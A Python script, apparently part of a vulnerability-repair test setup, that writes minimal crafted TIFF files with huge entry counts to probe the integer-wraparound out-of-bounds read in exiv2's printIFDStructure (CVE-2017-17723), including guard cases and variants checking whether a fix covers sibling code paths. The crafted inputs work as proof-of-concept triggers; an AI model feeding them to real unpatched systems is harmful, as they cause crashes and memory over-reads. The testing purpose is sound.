#!/usr/bin/env python3
"""Generate crafted little-endian TIFF files that probe the printIFDStructure
buffer-size invariant of exiv2.cve-2017-17723.

Each file is a minimal TIFF: an 8-byte header pointing at one IFD at offset 8,
an IFD with a single 12-byte entry (tag, type, count, value/offset) and a zero
next-IFD offset. The value/offset field is set to a large value beyond EOF so
that the `io.read(buf.pData_, count*size)` fill in printIFDStructure reads
nothing; this isolates the subsequent byteSwap2/byteSwap4/recursive reads of the
display buffer from an io.read write overflow.

The reported defect: printIFDStructure allocates
    DataBuf buf(size*count + pad + 20)
where size, count and pad are uint32_t, so size*count+pad+20 wraps modulo 2**32.
A crafted huge count shrinks the buffer, and the display loop (byteSwap2 for
short types, byteSwap4 for long/ifd/rational) and the recursive-descent loop
(byteSwap4, bound by count) then read past the undersized buffer (CWE-125).

The script writes the case files into OUTDIR/cases/ and a manifest
OUTDIR/manifest.tsv with one row `name<TAB>tag<TAB>type<TAB>count<TAB>group`.

Usage: tiffbyteswap_make_cases.py OUTDIR
"""
import struct
import sys
from pathlib import Path

# TIFF type codes
T_ASCII = 2      # isStringType, size 1, pad 1
T_SHORT = 3      # is2ByteType, size 2  -> display byteSwap2
T_LONG = 4       # is4ByteType, size 4  -> display byteSwap4
T_RATIONAL = 5   # is8ByteType, size 8  -> display byteSwap4 x2
T_IFD = 13       # is4ByteType, size 4  -> recursive byteSwap4 (type==tiffIfd)

BIG_OFFSET = 0x7FFFFFFF  # value/offset field, beyond EOF of a ~26-byte file


def tiff(tag, type_, count, value=BIG_OFFSET):
    hdr = b"II" + struct.pack("<H", 0x2A) + struct.pack("<I", 8)
    ifd = struct.pack("<H", 1)  # one entry
    entry = struct.pack("<HHII", tag, type_, count & 0xFFFFFFFF, value & 0xFFFFFFFF)
    nxt = struct.pack("<I", 0)
    return hdr + ifd + entry + nxt


CASES = [
    # group, name, tag, type, count
    # in-range valid counts: size*count+pad+20 <= file size (26), no overflow,
    # every read inside the buffer; printed identically on all builds
    ("guard", "guard_long_n1", 0, T_LONG, 1),
    ("guard", "guard_short_n3", 0, T_SHORT, 3),
    ("guard", "guard_ifd_n1", 0, T_IFD, 1),
    ("guard", "guard_string_n5", 0, T_ASCII, 5),
    # recursive byteSwap4 (type==tiffIfd), bound by count: the PoC family
    ("ifd_recur", "ifd_recur_n4294967295", 0, T_IFD, 0xFFFFFFFF),  # buf 16 (PoC shape)
    ("ifd_recur", "ifd_recur_n1073741824", 0, T_IFD, 0x40000000),  # buf 20
    ("ifd_recur", "ifd_recur_n1073741828", 0, T_IFD, 0x40000004),  # buf 36
    # recursive via tag ExifTag 0x8769 with a long type
    ("exif_recur", "exif_recur_n4294967295", 0x8769, T_LONG, 0xFFFFFFFF),
    # long display byteSwap4, bound by kount<=5: boundary at buf 20
    ("long_disp", "long_disp_n1073741820", 0, T_LONG, 0x3FFFFFFC),  # buf 4
    ("long_disp", "long_disp_n1073741821", 0, T_LONG, 0x3FFFFFFD),  # buf 8
    ("long_disp", "long_disp_n1073741822", 0, T_LONG, 0x3FFFFFFE),  # buf 12
    ("long_disp", "long_disp_n1073741823", 0, T_LONG, 0x3FFFFFFF),  # buf 16
    ("long_disp", "long_disp_n1073741824", 0, T_LONG, 0x40000000),  # buf 20 -> OK
    # short display byteSwap2 (sibling of byteSwap4): the gold-patch leftover
    ("short_disp", "short_disp_n2147483640", 0, T_SHORT, 0x7FFFFFF8),  # buf 4
    ("short_disp", "short_disp_n2147483641", 0, T_SHORT, 0x7FFFFFF9),  # buf 6
    ("short_disp", "short_disp_n2147483642", 0, T_SHORT, 0x7FFFFFFA),  # buf 8
    ("short_disp", "short_disp_n2147483643", 0, T_SHORT, 0x7FFFFFFB),  # buf 10 -> OK
    # rational display byteSwap4 x2
    ("rat_disp", "rat_disp_n536870910", 0, T_RATIONAL, 0x1FFFFFFE),  # buf 4
    ("rat_disp", "rat_disp_n536870911", 0, T_RATIONAL, 0x1FFFFFFF),  # buf 12
    # string display binaryToString (clamped to buf.size_, must stay safe)
    ("string_disp", "string_disp_n4294967295", 0, T_ASCII, 0xFFFFFFFF),  # buf 20
    ("string_disp", "string_disp_n4294967280", 0, T_ASCII, 0xFFFFFFF0),  # buf 5
]


def main():
    outdir = Path(sys.argv[1])
    cdir = outdir / "cases"
    cdir.mkdir(parents=True, exist_ok=True)
    man = outdir / "manifest.tsv"
    with man.open("w") as f:
        for group, name, tag, type_, count in CASES:
            (cdir / (name + ".tiff")).write_bytes(tiff(tag, type_, count))
            f.write(f"{name}\t{tag}\t{type_}\t{count}\t{group}\n")
    print(f"wrote {len(CASES)} cases to {cdir}")
    print(f"manifest {man}")


if __name__ == "__main__":
    main()
